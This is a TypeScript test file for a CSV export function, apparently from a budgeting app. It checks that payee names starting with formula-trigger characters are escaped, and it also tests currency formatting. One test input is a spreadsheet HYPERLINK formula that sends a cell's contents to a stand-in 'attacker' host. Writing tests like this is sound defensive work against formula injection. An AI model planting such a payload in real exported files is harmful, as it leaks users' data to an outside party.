import { parse as csvParse } from 'csv-parse/sync';

import * as db from '#server/db';
import { setDefaultCurrencyCode } from '#server/util/currency';

import { exportToCSV } from './export-to-csv';

beforeEach(global.emptyDatabase());

describe('exportToCSV', () => {
  const accounts = [{ id: 'a1', name: 'Checking' }];
  const categoryGroups = [
    { name: 'Income', categories: [{ id: 'c1', name: 'Salary' }] },
  ];

  function makeTransaction(overrides: Record<string, unknown> = {}) {
    return {
      account: 'a1',
      date: '2026-01-01',
      payee: 'p1',
      notes: '',
      category: 'c1',
      amount: 10000,
      cleared: false,
      reconciled: false,
      ...overrides,
    };
  }

  async function payeeCell(payeeName: string, amount = 10000) {
    const csv = await exportToCSV(
      [makeTransaction({ amount })],
      accounts,
      categoryGroups,
      [{ id: 'p1', name: payeeName }],
    );
    const rows = csvParse(csv, { columns: true }) as Array<
      Record<string, string>
    >;
    return { row: rows[0], csv };
  }

  it.each([
    ['=HYPERLINK("http://attacker/?d="&B2,"x")'],
    ['=1+1'],
    ['+1+1'],
    ['-2+3'],
    ['@SUM(1+1)'],
    ['\tHELLO'],
    ['\rHELLO'],
  ])('prefixes a payee starting with %j with a single quote', async payload => {
    const { row } = await payeeCell(payload);
    expect(row.Payee).toBe("'" + payload);
  });

  it('does not prefix payees without a leading trigger character', async () => {
    const { row } = await payeeCell('Acme Corp');
    expect(row.Payee).toBe('Acme Corp');
  });

  it('does not prefix negative numeric amounts', async () => {
    const { row } = await payeeCell('Acme', -2500);
    expect(row.Amount).toBe('-25');
  });

  it('uses 2dp for JPY when feature flag is off', async () => {
    await setDefaultCurrencyCode('JPY');
    const { row } = await payeeCell('Acme', 1234);
    expect(row.Amount).toBe('12.34');
  });

  it('formats amounts using 0dp for JPY when feature flag is on', async () => {
    db.runQuery(
      "INSERT INTO preferences (id, value) VALUES ('flags.currencyPrecision', 'true')",
    );
    await setDefaultCurrencyCode('JPY');
    const { row } = await payeeCell('Acme', 1234);
    expect(row.Amount).toBe('1234');
  });
});
